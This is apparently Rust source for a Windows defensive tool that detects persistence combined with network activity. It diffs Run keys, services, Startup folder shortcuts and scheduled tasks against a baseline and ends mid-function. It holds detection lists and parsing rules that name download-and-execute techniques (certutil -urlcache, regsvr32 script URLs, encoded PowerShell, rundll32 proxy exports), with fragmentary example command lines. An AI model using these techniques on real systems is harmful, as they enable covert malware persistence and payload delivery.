//! "Installed itself and phones home" (INTELLIGENCE_BATCH3_PLAN P5, ATT&CK
//! T1547.001 Run keys / T1543.003 services / T1053.005 scheduled tasks).
//!
//! Malware's first two moves are: make sure it starts with Windows, then call
//! home. Either alone is ordinary (installers add Run entries, everything
//! talks to the internet); together, for a program with no standing, they are
//! the pattern. This module watches the places Windows starts programs from —
//!
//! - HKCU/HKLM `…\CurrentVersion\Run` and `RunOnce` (+ the 32-bit view),
//! - `HKLM\SYSTEM\CurrentControlSet\Services` (Win32 services; for shared
//!   svchost services the real code is `Parameters\ServiceDll`),
//! - both Startup folders (shortcuts are resolved: MS-SHLLINK LinkInfo),
//! - scheduled tasks (`C:\Windows\System32\Tasks`, readable only as
//!   Administrator — the coverage says so otherwise),
//!
//! — diffs them against a persisted baseline, and judges the **target**, not
//! the writer (the registry doesn't say who wrote it). The app raises
//! PERSIST+NET only when a new or changed entry's program is interesting
//! (unsigned, freshly downloaded, in a user-writable folder, an impostor, or
//! a script host running something from such a folder) **and** that program
//! reached the internet within 10 minutes of the entry appearing. Every new
//! entry is still noted, calmly, in NEW TODAY.

use std::collections::HashMap;
use std::fs;
use std::path::{Path, PathBuf};

use serde::{Deserialize, Serialize};

use crate::core::identity::PathClass;

pub const TAG: &str = "PERSIST+NET";
/// A new entry and a connection this close together belong together.
pub const JOIN_SECS: f64 = 600.0;
const MAX_BASELINE: usize = 8000;
/// What the reader can see, by baseline format. 2: every action of a task
/// (`\Task #2`, …), Run values over 4 095 characters, service ImagePaths
/// over 2 047, and values too long to read at all. A baseline saved by an
/// older format learns these silently once, the way a widened view does:
/// they were there before, only unreadable.
const BASELINE_FORMAT: u8 = 2;
/// The data of a startup value too long to read (over 1 MB).
pub const TOO_LONG: &str = "\u{2026} (too long to read)";

// ── Where ──────────────────────────────────────────────────────────

#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash, Serialize, Deserialize)]
pub enum Location {
    RunUser,
    RunOnceUser,
    RunMachine,
    RunOnceMachine,
    RunMachine32,
    RunOnceMachine32,
    StartupUser,
    StartupAll,
    Service,
    Task,
}

impl Location {
    /// Plain words, as the alert says it.
    pub fn label(self) -> &'static str {
        match self {
            Location::RunUser          => "your Run key (HKCU\\\u{2026}\\Run)",
            Location::RunOnceUser      => "your RunOnce key (HKCU\\\u{2026}\\RunOnce)",
            Location::RunMachine       => "the machine's Run key (HKLM\\\u{2026}\\Run)",
            Location::RunOnceMachine   => "the machine's RunOnce key (HKLM\\\u{2026}\\RunOnce)",
            Location::RunMachine32     => "the machine's 32-bit Run key (HKLM\\\u{2026}\\WOW6432Node\\\u{2026}\\Run)",
            Location::RunOnceMachine32 => "the machine's 32-bit RunOnce key (HKLM\\\u{2026}\\WOW6432Node\\\u{2026}\\RunOnce)",
            Location::StartupUser      => "your Startup folder",
            Location::StartupAll       => "the all-users Startup folder",
            Location::Service          => "a Windows service",
            Location::Task             => "a scheduled task",
        }
    }

    pub fn technique(self) -> &'static str {
        match self {
            Location::Service => "T1543.003",
            Location::Task    => "T1053.005",
            _                 => "T1547.001",
        }
    }

    /// Can the Action Center remove (and restore) it?
    pub fn removable(self) -> bool {
        !matches!(self, Location::Service | Location::Task)
    }

    /// Removing it needs Administrator.
    pub fn machine_wide(self) -> bool {
        matches!(self, Location::RunMachine | Location::RunOnceMachine | Location::RunMachine32
            | Location::RunOnceMachine32 | Location::StartupAll | Location::Service | Location::Task)
    }

    /// Registry path under HKCU / HKLM for Run locations.
    pub fn reg_path(self) -> Option<(bool, &'static str)> {
        const RUN: &str = r"Software\Microsoft\Windows\CurrentVersion\Run";
        const ONCE: &str = r"Software\Microsoft\Windows\CurrentVersion\RunOnce";
        const RUN32: &str = r"Software\WOW6432Node\Microsoft\Windows\CurrentVersion\Run";
        const ONCE32: &str = r"Software\WOW6432Node\Microsoft\Windows\CurrentVersion\RunOnce";
        Some(match self {
            Location::RunUser => (false, RUN), Location::RunOnceUser => (false, ONCE),
            Location::RunMachine => (true, RUN), Location::RunOnceMachine => (true, ONCE),
            Location::RunMachine32 => (true, RUN32), Location::RunOnceMachine32 => (true, ONCE32),
            _ => return None,
        })
    }
}

/// One way something starts with Windows.
#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct Entry {
    pub loc:  Location,
    /// Value name / file name / service name / task path.
    pub name: String,
    /// What runs: a command line, a shortcut's target (+ arguments), an
    /// ImagePath (+ ServiceDll), a task's command (+ arguments).
    pub data: String,
    /// Registry value type (1 REG_SZ, 2 REG_EXPAND_SZ) — for an exact restore.
    pub reg_type: u32,
    /// The file (Startup folder entries).
    pub file: Option<String>,
    /// A shared-svchost service's real code (`Parameters\ServiceDll`).
    pub dll: Option<String>,
}

impl Entry {
    pub fn key(&self) -> String { format!("{:?}|{}", self.loc, self.name.to_ascii_lowercase()) }
}

// ── What runs ──────────────────────────────────────────────────────

/// `%NAME%` → value (unknown names are left as they are).
pub fn expand_env(s: &str, lookup: impl Fn(&str) -> Option<String>) -> String {
    let mut out = String::with_capacity(s.len());
    let mut rest = s;
    while let Some(a) = rest.find('%') {
        out.push_str(&rest[..a]);
        let after = &rest[a + 1..];
        match after.find('%') {
            Some(b) if b > 0 && !after[..b].contains(['\\', ' ', '"']) => {
                let name = &after[..b];
                match lookup(name) {
                    Some(v) => out.push_str(&v),
                    None => { out.push('%'); out.push_str(name); out.push('%'); }
                }
                rest = &after[b + 1..];
            }
            _ => { out.push('%'); rest = after; }
        }
    }
    out.push_str(rest);
    out
}

/// Split a command line into tokens, honouring double quotes.
pub fn tokens(s: &str) -> Vec<String> {
    let mut out = Vec::new();
    let mut cur = String::new();
    let mut quoted = false;
    let mut any = false;
    for c in s.chars() {
        match c {
            '"' => { quoted = !quoted; any = true; }
            c if c.is_whitespace() && !quoted => {
                if any || !cur.is_empty() { out.push(std::mem::take(&mut cur)); any = false; }
            }
            c => { cur.push(c); any = true; }
        }
    }
    if any || !cur.is_empty() { out.push(cur); }
    out
}

/// Windows tools take an en-dash, em-dash or horizontal bar where a switch's
/// '-' goes ("certutil –urlcache"): at the start of an argument it is '-'.
fn dash_switch(a: String) -> String {
    if a.starts_with(['\u{2013}', '\u{2014}', '\u{2015}']) {
        let mut c = a.chars();
        c.next();
        format!("-{}", c.as_str())
    } else { a }
}

const EXE_EXT: &[&str] = &[".exe", ".com", ".bat", ".cmd", ".scr", ".pif"];

/// What a command line starts, and what it hands its payload to.
#[derive(Debug, Clone, PartialEq, Default)]
pub struct Target {
    /// The program Windows starts (absolute path when resolvable).
    pub exe:     String,
    /// For script hosts: the file they run (a DLL, a script), if any.
    pub payload: Option<String>,
    /// For script hosts: what they run when it isn't a file.
    pub note:    Option<&'static str>,
    /// The internet host it fetches from at every logon (a URL argument).
    pub fetch:   Option<String>,
    /// For wrappers (cmd, conhost, forfiles, pcalua, wmic): the program they
    /// start — it is the one that goes online (`certutil` under `conhost`).
    pub runner:  Option<String>,
}

/// Windows programs that fetch, decode or start code for whoever runs them —
/// a URL argument to any of them is worth naming.
const FETCHERS: &[&str] = &[
    "certutil.exe", "bitsadmin.exe", "msiexec.exe", "curl.exe", "wget.exe", "mshta.exe", "regsvr32.exe",
    "rundll32.exe", "powershell.exe", "pwsh.exe", "wmic.exe", "msbuild.exe", "installutil.exe",
    "regasm.exe", "regsvcs.exe", "cmstp.exe", "odbcconf.exe", "forfiles.exe", "pcalua.exe", "conhost.exe",
    "explorer.exe", "hh.exe", "msxsl.exe", "presentationhost.exe", "ieexec.exe", "finger.exe", "esentutl.exe",
    "expand.exe", "extrac32.exe", "replace.exe", "desktopimgdownldr.exe", "certreq.exe", "xwizard.exe",
];

/// Is `a` a URL (http, https, ftp, file share by URL)?
fn is_url(a: &str) -> bool {
    let l = a.trim_matches(['"', '\'']).to_ascii_lowercase();
    ["http://", "https://", "ftp://", "\\\\"].iter().any(|p| l.starts_with(p) && l.len() > p.len())
        && !l.starts_with("\\\\?\\") && !l.starts_with("\\\\.\\")
}

/// The host of a URL argument ("http://1.2.3.4:8080/a.exe" → "1.2.3.4",
/// "\\srv\share\x" → "srv").
pub fn url_host(a: &str) -> Option<String> {
    let l = a.trim_matches(['"', '\'']);
    let rest = l.find("://").map(|i| &l[i + 3..]).or_else(|| l.strip_prefix("\\\\"))?;
    let end = rest.find(['/', '\\', '?', '#']).unwrap_or(rest.len());
    let auth = &rest[..end];
    let auth = auth.rsplit('@').next().unwrap_or(auth);
    let host = if let Some(v6) = auth.strip_prefix('[') { v6.split(']').next().unwrap_or(v6) }
               else { auth.split(':').next().unwrap_or(auth) };
    (!host.is_empty()).then(|| host.to_ascii_lowercase())
}

/// Re-join argument tokens, quoting the ones with spaces (so a nested
/// command line parses the way the program would see it).
fn join_args(args: &[String]) -> String {
    args.iter().map(|a| if a.is_empty() || a.contains(char::is_whitespace) { format!("\"{}\"", a) } else { a.clone() })
        .collect::<Vec<_>>().join(" ")
}

/// Parse a command line (Run value, task command, ImagePath). `sysroot` is
/// the Windows folder ("C:\Windows"); env lookups expand `%VAR%`.
pub fn parse_command(cmd: &str, sysroot: &str, lookup: impl Fn(&str) -> Option<String>) -> Target {
    parse_inner(cmd, sysroot, &lookup, 0)
}

/// How deep the wrapper chain may nest ("cmd /c cmd /c …"); past this the
/// parse stops rather than overflowing the stack on a hostile entry.
const MAX_WRAPPER_DEPTH: u32 = 8;

/// `rundll32 x.dll,Export` exports whose real job is to run the *next*
/// argument, not the DLL (so the DLL alone tells you nothing).
const RUNDLL_PROXIES: &[&str] = &[
    "fileprotocolhandler", "shellexec_rundll", "control_rundll", "control_rundllashost",
    "launchapplication", "routethecall", "launchinfsection", "launchinfsectionex", "openurl",
];

/// Split a wrapped command's tokens on the cmd separators `&`, `&&`, `|`, `||`
/// (each a token of its own after `tokens()`), so every stage is parsed.
fn split_chain(parts: &[String]) -> Vec<Vec<String>> {
    let mut out = Vec::new();
    let mut cur = Vec::new();
    for p in parts {
        if !p.is_empty() && p.chars().all(|c| c == '&' || c == '|') {
            if !cur.is_empty() { out.push(std::mem::take(&mut cur)); }
        } else {
            cur.push(p.clone());
        }
    }
    if !cur.is_empty() { out.push(cur); }
    out
}

/// How much a parsed stage tells us (to keep the worst stage of a chain).
fn target_score(t: &Target) -> u8 {
    (t.note.is_some() as u8) * 4 + (t.fetch.is_some() as u8) * 2 + (t.payload.is_some() as u8)
}

fn parse_inner(cmd: &str, sysroot: &str, lookup: &dyn Fn(&str) -> Option<String>, depth: u32) -> Target {
    if depth > MAX_WRAPPER_DEPTH {
        return Target { note: Some("nested too deep"), ..Default::default() };
    }
    let mut s = expand_env(cmd.trim(), lookup);
    for pre in [r"\??\", r"\\?\"] {
        if let Some(r) = s.strip_prefix(pre) { s = r.to_string(); }
    }
    if let Some(r) = strip_ci(&s, r"\systemroot\") { s = format!(r"{}\{}", sysroot, r); }
    let (exe, rest) = if let Some(q) = s.strip_prefix('"') {
        match q.find('"') { Some(e) => (q[..e].to_string(), q[e + 1..].to_string()), None => (q.to_string(), String::new()) }
    } else {
        // Unquoted: the first executable extension followed by the end or a space
        // (handles "C:\Program Files\Vendor App\svc.exe -x"). A bare first word
        // ("certutil -decode a.txt b.exe") is the program itself: only a path
        // can hold spaces.
        let lower = s.to_ascii_lowercase();
        let first = tokens(&s).into_iter().next().unwrap_or_default();
        let bare = !first.is_empty() && !first.contains(['\\', '/', ':']);
        let hit = if bare { Some(first.len()).filter(|&n| s.get(..n).map_or(false, |h| h.eq_ignore_ascii_case(&first))) } else { None }
            .or_else(|| EXE_EXT.iter().filter_map(|ext| {
                let mut from = 0;
                while let Some(i) = lower[from..].find(ext) {
                    let end = from + i + ext.len();
                    // Not inside a URL ("http://1.2.3.4/a.exe" isn't the program).
                    let word = lower[..from + i].rsplit(char::is_whitespace).next().unwrap_or("");
                    if (end == lower.len() || lower[end..].starts_with(char::is_whitespace)) && !word.contains("://") { return Some(end); }
                    from = end;
                }
                None
            }).min());
        // A switch before that ".exe" ("…\certutil -urlcache … out.exe") means
        // it is an argument: the program is the first word (Windows adds .exe).
        let switch_before = |end: usize| tokens(&s[..end]).into_iter().skip(1).map(dash_switch).any(|a|
            (a.starts_with('-') || a.starts_with('/')) && a.chars().nth(1).map_or(false, |c| c.is_ascii_alphanumeric()));
        let hit = hit.filter(|&end| bare || !switch_before(end));
        match hit {
            Some(end) => (s[..end].to_string(), s[end..].to_string()),
            None => {
                let t = tokens(&s);
                (t.first().cloned().unwrap_or_default(), t.get(1..).map(|r| r.join(" ")).unwrap_or_default())
            }
        }
    };
    let exe = absolutize(exe.trim(), sysroot);
    let args: Vec<String> = tokens(&rest).into_iter().map(dash_switch).collect();
    let name = crate::core::identity::exe_name(&exe);
    let mut t = Target { exe, payload: None, note: None, fetch: None, runner: None };
    let first_path = |args: &[String]| args.iter().find(|a| !a.starts_with('/') && !a.starts_with('-')).cloned();
    let low: Vec<String> = args.iter().map(|a| a.to_ascii_lowercase()).collect();
    // A switch, in either Windows spelling ("-urlcache" / "/urlcache").
    let has = |names: &[&str]| low.iter().position(|a| {
        let b = a.trim_start_matches(['-', '/']);
        a.len() > b.len() && names.contains(&b.split(':').next().unwrap_or(b))
    });
    // The last argument that is neither a switch nor a URL (an output file).
    let last_file = |args: &[String]| args.iter().rev()
        .find(|a| !a.starts_with('/') && !a.starts_with('-') && !is_url(a)).cloned();
    // A wrapper that starts another command: that command, parsed again.
    let nested = |t: &mut Target, inner: Target| {
        t.payload = inner.payload.clone().or(Some(inner.exe.clone())).filter(|e| !e.is_empty());
        t.runner = Some(inner.exe.clone()).filter(|e| !e.is_empty());
        t.note = inner.note;
        t.fetch = inner.fetch;
    };
    match name.as_str() {
        "rundll32.exe" => {
            // "rundll32 x.dll,Export [arg]". A proxy-run export (FileProtocolHandler,
            // ShellExec_RunDLL, Control_RunDLL …) runs its next argument — that
            // program is the payload, not the signed Windows DLL.
            if let Some(i) = args.iter().position(|a| !a.starts_with('/') && !a.starts_with('-')) {
                let spec = &args[i];
                let dll = spec.split(',').next().unwrap_or(spec).to_string();
                let export = spec.split(',').nth(1).unwrap_or("").trim().to_ascii_lowercase();
                let proxied = RUNDLL_PROXIES.iter().any(|p| export.starts_with(p));
                let next = args[i + 1..].iter().find(|a| !a.starts_with('/') && !a.starts_with('-')).cloned();
                t.payload = if proxied { next.or(Some(dll)) } else { Some(dll) };
            }
        }
        "regsvr32.exe" => {
            t.payload = args.iter().rev().find(|a| !a.starts_with('/') && !a.starts_with('-')).cloned();
            // "/i:" and "-i:" are the same switch; the script may be a URL or a UNC path.
            if low.iter().any(|a| {
                let v = a.strip_prefix("/i:").or_else(|| a.strip_prefix("-i:")).unwrap_or("");
                v.starts_with("http") || v.starts_with("\\\\")
            }) { t.note = Some("a script fetched from the internet (regsvr32)"); }
        }
        "wscript.exe" | "cscript.exe" => t.payload = first_path(&args),
        "mshta.exe" => {
            let a = first_path(&args);
            if a.as_deref().map_or(false, |x| x.to_ascii_lowercase().starts_with("http") || x.to_ascii_lowercase().starts_with("javascript:") || x.to_ascii_lowercase().starts_with("vbscript:")) {
                t.note = Some("a web page or inline script run as a program (mshta)");
            } else { t.payload = a; }
        }
        "powershell.exe" | "pwsh.exe" => {
            // PowerShell takes any unambiguous prefix of a switch ("-enco", "-win").
            let mut file_payload = None;
            let mut encoded = false;
            let mut hidden = false;
            let mut command = false;
            for (i, a) in args.iter().enumerate() {
                let Some(sw) = a.strip_prefix('-') else { continue };
                let sw = sw.to_ascii_lowercase();
                let is = |full: &str, min: usize| sw.len() >= min && sw.len() <= full.len() && full.starts_with(&sw);
                if sw == "e" || sw == "ec" || is("encodedcommand", 3) { encoded = true; }
                else if sw == "f" || is("file", 2) { file_payload = args.get(i + 1).cloned(); }
                else if sw == "c" || is("command", 3) { command = true; }
                else if sw == "w" || is("windowstyle", 2) {
                    if args.get(i + 1).map_or(false, |v| v.eq_ignore_ascii_case("hidden")) { hidden = true; }
                }
            }
            // No -Command but a non-file positional argument: an inline command.
            let positional = !command && !encoded && file_payload.is_none()
                && args.iter().any(|a| !a.starts_with('-') && {
                    let l = a.to_ascii_lowercase();
                    !l.ends_with(".ps1") && !a.contains(['\\', '/', ':'])
                });
            if let Some(p) = file_payload { t.payload = Some(p); }
            else if encoded { t.note = Some("an encoded PowerShell command"); }
            else if hidden { t.note = Some("a hidden PowerShell window"); }
            else if command || positional { t.note = Some("an inline PowerShell command"); }
        }
        "cmd.exe" => {
            if let Some(i) = args.iter().position(|a| ["/c", "/k", "/r"].iter().any(|f| a.eq_ignore_ascii_case(f))) {
                // `cmd /c "certutil … "` — the whole command in one quoted
                // argument — is the common form; `^` is cmd's escape character.
                let raw: Vec<String> = if args.len() == i + 2 && args[i + 1].contains(char::is_whitespace) {
                    tokens(&args[i + 1].replace('^', ""))
                } else {
                    args[i + 1..].iter().map(|a| a.replace('^', "")).collect()
                };
                // `a & b`, `a && b`, `a || b`, `a | b`: parse every stage, keep
                // the worst — the harmless `rem` can't hide the certutil after it.
                let strip_start = |mut parts: Vec<String>| {
                    // `start [/switches] ["title"] [/switches] program`.
                    if parts.first().map_or(false, |a| a.eq_ignore_ascii_case("start")) {
                        parts.remove(0);
                        let looks_run = |a: &str| a.contains(['\\', '/', ':']) || EXE_EXT.iter().any(|e| a.to_ascii_lowercase().ends_with(e));
                        while parts.first().map_or(false, |a| a.starts_with('/')) { parts.remove(0); }
                        if parts.len() >= 2 && (parts[0].is_empty() || !looks_run(&parts[0])) { parts.remove(0); }
                        while parts.first().map_or(false, |a| a.starts_with('/')) { parts.remove(0); }
                    }
                    parts
                };
                let mut best: Option<Target> = None;
                for seg in split_chain(&raw) {
                    let parts = strip_start(seg);
                    if parts.is_empty() { continue; }
                    let inner = parse_inner(&join_args(&parts), sysroot, lookup, depth + 1);
                    best = Some(match best {
                        Some(b) if target_score(&b) >= target_score(&inner) => b,
                        _ => inner,
                    });
                }
                // Keep the inner program's payload, the way `nested()` does —
                // `cmd /c rundll32 e.dll,Run` must not collapse to rundll32.
                if let Some(inner) = best { nested(&mut t, inner); }
            }
        }
        // Download / decode at every logon. The payload is the file written.
        "certutil.exe" => {
            if has(&["urlcache", "verifyctl"]).is_some() && args.iter().any(|a| is_url(a)) {
                t.note = Some("a file downloaded at every logon (certutil)");
                t.payload = last_file(&args);
            } else if has(&["decode", "decodehex"]).is_some() {
                t.note = Some("a file decoded from text (certutil)");
                t.payload = last_file(&args);
            }
        }
        "bitsadmin.exe" => {
            if let Some(i) = has(&["setnotifycmdline"]) {
                t.note = Some("a command run when a download finishes (bitsadmin)");
                t.payload = args.get(i + 2).cloned().filter(|a| !a.eq_ignore_ascii_case("null"));
            } else if has(&["transfer", "addfile"]).is_some() {
                t.note = Some("a file downloaded at every logon (bitsadmin)");
                t.payload = last_file(&args);
            }
        }
        "msiexec.exe" => {
            // /i install, /package, /y and /j advertise, /z unregister a DLL.
            if let Some(i) = has(&["i", "package", "y", "j", "z"]) {
                match args.get(i + 1) {
                    Some(a) if is_url(a) => t.note = Some("an installer fetched from the internet (msiexec)"),
                    Some(a) => t.payload = Some(a.clone()),
                    None => {}
                }
            }
        }
        "curl.exe" | "wget.exe" => {
            // curl takes "host/path" without a scheme too.
            let out_i = low.iter().position(|a| matches!(a.as_str(), "-o" | "--output" | "--output-document"))
                .or_else(|| args.iter().position(|a| a == "-O"));
            // The host may carry a ":port" ("1.2.3.4:8080/a.exe"): judge the host alone.
            let schemeless = args.iter().enumerate().find(|(j, a)| Some(j.wrapping_sub(1)) != out_i && !a.starts_with('-')
                && a.split('/').next().map_or(false, |h| {
                    let host = h.rsplit_once(':').filter(|(_, port)| !port.is_empty() && port.bytes().all(|c| c.is_ascii_digit())).map_or(h, |(host, _)| host);
                    host.contains('.') && !host.contains('\\') && !host.contains(':')
                }) && a.contains('/'));
            if t.fetch.is_none() { t.fetch = schemeless.and_then(|(_, a)| url_host(&format!("http://{}", a))); }
            if args.iter().any(|a| is_url(a)) || schemeless.is_some() {
                t.note = Some("a file downloaded at every logon");
                let out = low.iter().position(|a| matches!(a.as_str(), "-o" | "--output" | "--output-document"))
                    .or_else(|| args.iter().position(|a| a == "-O"));
                t.payload = out.and_then(|i| args.get(i + 1)).cloned();
            }
        }
        // Wrappers that start another program.
        "forfiles.exe" => {
            if let Some(i) = has(&["c"]) {
                if let Some(cmd) = args.get(i + 1) { nested(&mut t, parse_inner(cmd, sysroot, lookup, depth + 1)); }
            }
        }
        "pcalua.exe" => {
            if let Some(i) = has(&["a"]) { nested(&mut t, parse_inner(&join_args(&args[i + 1..]), sysroot, lookup, depth + 1)); }
        }
        "conhost.exe" => {
            // "conhost.exe --headless cmd /c …" hides a console program.
            if let Some(i) = args.iter().position(|a| !a.starts_with("--") && !a.eq_ignore_ascii_case("0xffffffff") && !a.starts_with('-')) {
                nested(&mut t, parse_inner(&join_args(&args[i..]), sysroot, lookup, depth + 1));
                if t.note.is_none() && low.iter().any(|a| a == "--headless") { t.note = Some("a console program with its window hidden (conhost)"); }
            }
        }
        "explorer.exe" => {
            // "explorer /root,C:\x\e.exe" runs the path after the comma; a plain
            // "explorer C:\x\e.exe" is the first non-switch argument.
            let rooted = args.iter().find_map(|a| {
                let l = a.to_ascii_lowercase();
                (l.starts_with("/root,") || l.starts_with("-root,")).then(|| a[6..].to_string())
            });
            t.payload = rooted.or_else(|| first_path(&args)).filter(|a| !is_url(a));
        }
        "wmic.exe" => {
            if let Some(i) = low.windows(2).position(|w| w[0] == "call" && w[1] == "create") {
                if let Some(cmd) = args.get(i + 2) { nested(&mut t, parse_inner(cmd, sysroot, lookup, depth + 1)); }
            } else if low.iter().any(|a| a.starts_with("/format:") && is_url(&a[8..])) {
                t.note = Some("a stylesheet script fetched from the internet (wmic)");
            }
        }
        // .NET and setup tools that run code from the file they are given.
        "installutil.exe" | "regasm.exe" | "regsvcs.exe" | "msbuild.exe" | "cmstp.exe" | "msxsl.exe" | "presentationhost.exe" =>
            t.payload = first_path(&args),
        "odbcconf.exe" => {
            t.payload = args.iter().map(|a| a.trim_matches(['{', '}'])).find(|a| a.to_ascii_lowercase().ends_with(".dll")).map(str::to_string);
            if t.payload.is_some() { t.note = Some("a DLL registered at every logon (odbcconf)"); }
        }
        _ => {}
    }
    if t.fetch.is_none() && FETCHERS.contains(&name.as_str()) {
        t.fetch = args.iter().find(|a| is_url(a)).and_then(|a| url_host(a));
    }
    // A payload named with no folder ("url.dll") is resolved the way the exe
    // is, so its location and signature can be judged (it isn't left Unknown).
    if let Some(p) = &t.payload {
        if !p.is_empty() && !p.contains(['\\', '/', ':']) && !p.starts_with('%') {
            t.payload = Some(absolutize(p, sysroot));
        }
    }
    t
}

/// Windows adds ".exe" to a program path whose file has no extension.
fn with_exe(p: &str) -> String {
    let file = p.rsplit('\\').next().unwrap_or(p);
    if file.contains('.') || file.is_empty() { p.to_string() } else { format!("{}.exe", p) }
}

fn strip_ci<'a>(s: &'a str, prefix: &str) -> Option<&'a str> {
    // `get`: a multi-byte character across the prefix length isn't a match (and no panic).
    s.get(..prefix.len()).map_or(false, |h| h.eq_ignore_ascii_case(prefix)).then(|| &s[prefix.len()..])
}

/// "system32\x.exe" / "rundll32.exe" / "powershell" → under the Windows
/// folder, the way Windows' search path finds them. A path still holding an
/// unexpanded `%VAR%` is left as it is (never guessed).
fn absolutize(p: &str, sysroot: &str) -> String {
    let b = p.as_bytes();
    if p.is_empty() || p.starts_with('%') || p.starts_with(r"\\") { return p.to_string(); }
    if b.len() > 2 && b[1] == b':' { return with_exe(p); }
    if p.contains('\\') { return with_exe(&format!(r"{}\{}", sysroot, p.trim_start_matches('\\'))); }
    // A bare name: Windows adds ".exe" when there is no extension.
    let file = if p.contains('.') { p.to_string() } else { format!("{}.exe", p) };
    match file.to_ascii_lowercase().as_str() {
        "powershell.exe" => format!(r"{}\System32\WindowsPowerShell\v1.0\{}", sysroot, file),
        _ => format!(r"{}\System32\{}", sysroot, file),
    }
}

// ── Shortcuts (MS-SHLLINK) ─────────────────────────────────────────

fn u16_at(b: &[u8], o: usize) -> Option<u16> { b.get(o..o + 2).map(|x| u16::from_le_bytes([x[0], x[1]])) }
fn u32_at(b: &[u8], o: usize) -> Option<u32> { b.get(o..o + 4).map(|x| u32::from_le_bytes([x[0], x[1], x[2], x[3]])) }

fn cstr_ansi(b: &[u8], o: usize) -> Option<String> {
    let s = b.get(o..)?;
    let n = s.iter().position(|&c| c == 0)?;
    Some(s[..n].iter().map(|&c| c as char).collect())
}

fn cstr_wide(b: &[u8], o: usize) -> Option<String> {
    let s = b.get(o..)?;
    let units: Vec<u16> = s.chunks_exact(2).map(|c| u16::from_le_bytes([c[0], c[1]])).take_while(|&u| u != 0).collect();
    Some(String::from_utf16_lossy(&units))
}

/// A shortcut's target path and arguments ("C:\x\y.exe" + " --flag"), from
/// its LinkInfo (local base path + suffix) and StringData. None when the
/// shortcut has no LinkInfo (Store / advertised shortcuts point at an ID
/// list only) or is malformed — never guessed.
pub fn lnk_target(b: &[u8]) -> Option<(String, String)> {
    if u32_at(b, 0)? != 0x4C { return None; }
    let flags = u32_at(b, 0x14)?;
    let unicode = flags & 0x80 != 0;
    let mut o = 0x4C;
    if flags & 0x1 != 0 { o += 2 + u16_at(b, o)? as usize; }
    let mut target = None;
    if flags & 0x2 != 0 {
        let li = o;
        let size = u32_at(b, li)? as usize;
        let hsize = u32_at(b, li + 4)?;
        let liflags = u32_at(b, li + 8)?;
        if liflags & 0x1 != 0 {
            let base = if hsize >= 0x24 {
                let off = u32_at(b, li + 0x1C)? as usize;
                if off != 0 { cstr_wide(b, li + off) } else { None }
            } else { None }.or_else(|| u32_at(b, li + 0x10).and_then(|off| cstr_ansi(b, li + off as usize)));
            let suffix = if hsize >= 0x24 {
                u32_at(b, li + 0x20).filter(|&x| x != 0).and_then(|off| cstr_wide(b, li + off as usize))
            } else { None }.or_else(|| u32_at(b, li + 0x18).and_then(|off| cstr_ansi(b, li + off as usize)));
            if let Some(base) = base.filter(|s| !s.is_empty()) {
                target = Some(format!("{}{}", base, suffix.unwrap_or_default()));
            }
        }
        o = li + size;
    }
    let target = target?;
    // StringData: NAME, RELATIVE_PATH, WORKING_DIR, ARGUMENTS, ICON — each only if flagged.
    let mut args = String::new();
    for (bit, is_args) in [(0x4, false), (0x8, false), (0x10, false), (0x20, true), (0x40, false)] {
        if flags & bit == 0 { continue; }
        let n = u16_at(b, o)? as usize;
        let bytes = if unicode { n * 2 } else { n };
        let raw = b.get(o + 2..o + 2 + bytes)?;
        if is_args {
            args = if unicode {
                String::from_utf16_lossy(&raw.chunks_exact(2).map(|c| u16::from_le_bytes([c[0], c[1]])).collect::<Vec<_>>())
            } else { raw.iter().map(|&c| c as char).collect() };
        }
        o += 2 + bytes;
    }
    Some((target, args))
}

// ── Scheduled tasks ────────────────────────────────────────────────

fn xml_text(xml: &str, tag: &str) -> Option<String> {
    let open = format!("<{}>", tag);
    let close = format!("</{}>", tag);
    let a = xml.find(&open)? + open.len();
    let b = xml[a..].find(&close)? + a;
    Some(xml[a..b].trim().replace("&quot;", "\"").replace("&amp;", "&").replace("&lt;", "<").replace("&gt;", ">").replace("&apos;", "'"))
}

/// Every `<Exec>` action of a task definition: command + arguments, in order.
/// A task can run several programs; the payload may be the second, not the first.
pub fn task_commands(xml: &str) -> Vec<String> {
    let mut out = Vec::new();
    let mut rest = xml;
    // "<Exec>" or "<Exec id=\u{2026}>" (the task schema allows an id on an action),
    // never "<ExecutionTimeLimit>".
    while let Some(i) = rest.match_indices("<Exec").map(|(i, _)| i)
        .find(|&i| rest[i + 5..].starts_with(|c: char| c == '>' || c.is_whitespace()))
    {
        let exec = &rest[i..];
        let end = exec.find("</Exec>").map(|e| e + "</Exec>".len()).unwrap_or(exec.len());
        let block = &exec[..end];
        if let Some(cmd) = xml_text(block, "Command") {
            let args = xml_text(block, "Arguments").unwrap_or_default();
            let cmd = if cmd.contains(' ') && !cmd.starts_with('"') { format!("\"{}\"", cmd) } else { cmd };
            out.push(if args.is_empty() { cmd } else { format!("{} {}", cmd, args) });
        }
        rest = &exec[end..];
    }
    out
}

/// The first `<Exec>` action of a task definition: command + arguments.
pub fn task_command(xml: &str) -> Option<String> {
    task_commands(xml).into_iter().next()
}

// ── Judgement ──────────────────────────────────────────────────────

/// What the app knows about one file.
#[derive(Debug, Clone, Default)]
pub struct FileFacts {
    /// None = not verified yet.
    pub signed:   Option<bool>,
    pub class:    Option<PathClass>,
    pub fresh:    bool,
    pub impostor: bool,
    /// This (name, publisher, folder) identity is long known here.
    pub established: bool,
}

/// Why a startup target deserves a look (empty = it doesn't): the program
/// itself, and — for a script host — what it's made to run.
pub fn interesting(t: &Target, exe: &FileFacts, payload: Option<&FileFacts>) -> Vec<String> {
    let mut why = Vec::new();
    if exe.impostor { why.push("it is an impostor of a program you have".to_string()); }
    if exe.signed == Some(false) { why.push("unsigned".to_string()); }
    if exe.fresh { why.push("downloaded in the last week".to_string()); }
    // A folder anyone can rewrite (per-user installs included) counts for
    // unsigned programs, and for signed ones only while their identity is new
    // here (Defender's platform in ProgramData moves with every update; a
    // freshly dropped signed tool doesn't).
    if let Some(c) = exe.class.filter(|c| c.replaceable()) {
        if exe.signed != Some(true) || !exe.established { why.push(format!("it lives in {}", c.label())); }
    }
    if let (Some(p), Some(f)) = (&t.payload, payload) {
        let pname = crate::core::identity::exe_name(p);
        if f.signed == Some(false) || f.fresh
            || f.class.map_or(false, |c| c.user_writable() || (c.replaceable() && f.signed != Some(true))) {
            let wher = f.class.map(|c| format!(" from {}", c.label())).unwrap_or_default();
            why.push(format!("it makes {} run {}{}", crate::core::identity::exe_name(&t.exe), pname, wher));
        }
    }
    if let Some(n) = t.note { why.push(format!("it runs {}", n)); }
